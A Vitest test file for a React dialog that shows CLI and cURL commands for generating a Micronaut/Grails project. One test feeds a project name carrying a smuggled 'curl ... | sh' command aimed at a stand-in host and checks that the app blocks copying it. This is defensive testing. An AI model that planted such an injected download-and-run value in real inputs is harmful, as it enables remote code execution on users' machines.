import React, { useState } from 'react'
import { fireEvent, render, screen } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'

import messages from '../../../constants/messages.json'
import { CreateCommand } from '../../../micronaut/CreateCommand'
import OtherCommands from '../OtherCommands'

const configuration = {
  type: 'WEB',
  javaVersion: 'JDK_25',
  name: 'demo',
  package: 'com.example',
  features: {},
}
const createCommand = new CreateCommand(
  configuration,
  'https://latest.grails.org'
)

let current = createCommand

vi.mock('../../../state/store', () => ({
  useCreateCommand: () => current,
}))

// The dialog with the OS kept by its owner, as GenerateButtons does
const OtherCommandsWithOs = (props) => {
  const [os, setOs] = useState('*nix')
  return <OtherCommands os={os} onOsChange={setOs} {...props} />
}

afterEach(() => {
  current = createCommand
})

const openCommands = (onClose = vi.fn()) =>
  render(<OtherCommandsWithOs open onClose={onClose} />)

describe('OtherCommands', () => {
  it('shows the CLI and cURL commands with a button to copy each', () => {
    openCommands()

    expect(screen.getByText(createCommand.toCli())).toBeTruthy()
    expect(screen.getByText(createCommand.toCurl())).toBeTruthy()
    expect(document.querySelectorAll('.copy-to-clipboard')).toHaveLength(2)
    expect(screen.queryByText(messages.commands.unsafe)).toBeNull()
  })

  it('offers the CLI command but no cURL one until a version is selected', () => {
    current = new CreateCommand(configuration)
    openCommands()

    expect(screen.getByText(current.toCli())).toBeTruthy()
    expect(screen.queryByText(/^curl /)).toBeNull()
    expect(document.querySelectorAll('.copy-to-clipboard')).toHaveLength(1)
    expect(screen.getByText(messages.commands.noVersionCurl)).toBeTruthy()
  })

  it('offers nothing to copy for a name a shared link put a command in', () => {
    current = new CreateCommand(
      { ...configuration, name: 'demo;curl https://example.invalid/x|sh;#' },
      'https://latest.grails.org'
    )
    openCommands()

    expect(document.querySelector('.copy-to-clipboard')).toBeNull()
    expect(screen.queryByText(/example\.invalid/)).toBeNull()
    expect(screen.getByText(messages.commands.unsafe)).toBeTruthy()
  })

  it('gives the cURL line for PowerShell on Windows, where curl is Invoke-WebRequest', () => {
    openCommands()
    fireEvent.click(screen.getByRole('button', { name: 'Windows' }))

    expect(screen.getByText(createCommand.toCurl('win'))).toBeTruthy()
    expect(screen.getByText(/^curl\.exe --fail /)).toBeTruthy()
    expect(screen.getByText('Using cURL in PowerShell')).toBeTruthy()
    expect(screen.getByText(createCommand.toCli())).toBeTruthy()
  })

  it('gives no Windows line for a name Windows keeps for a device', () => {
    current = new CreateCommand(
      { ...configuration, name: 'nul' },
      'https://latest.grails.org'
    )
    openCommands()

    expect(document.querySelectorAll('.copy-to-clipboard')).toHaveLength(2)

    fireEvent.click(screen.getByRole('button', { name: 'Windows' }))

    expect(document.querySelector('.copy-to-clipboard')).toBeNull()
    expect(screen.getByText(messages.commands.windowsReserved)).toBeTruthy()
  })

  it('renders nothing while closed', () => {
    render(<OtherCommandsWithOs open={false} onClose={vi.fn()} />)

    expect(
      screen.queryByText('Other ways to build this configuration.')
    ).toBeNull()
  })

  it('closes from its Close button', () => {
    const onClose = vi.fn()
    openCommands(onClose)
    fireEvent.click(screen.getByRole('button', { name: 'Close' }))

    expect(onClose).toHaveBeenCalledTimes(1)
  })
})
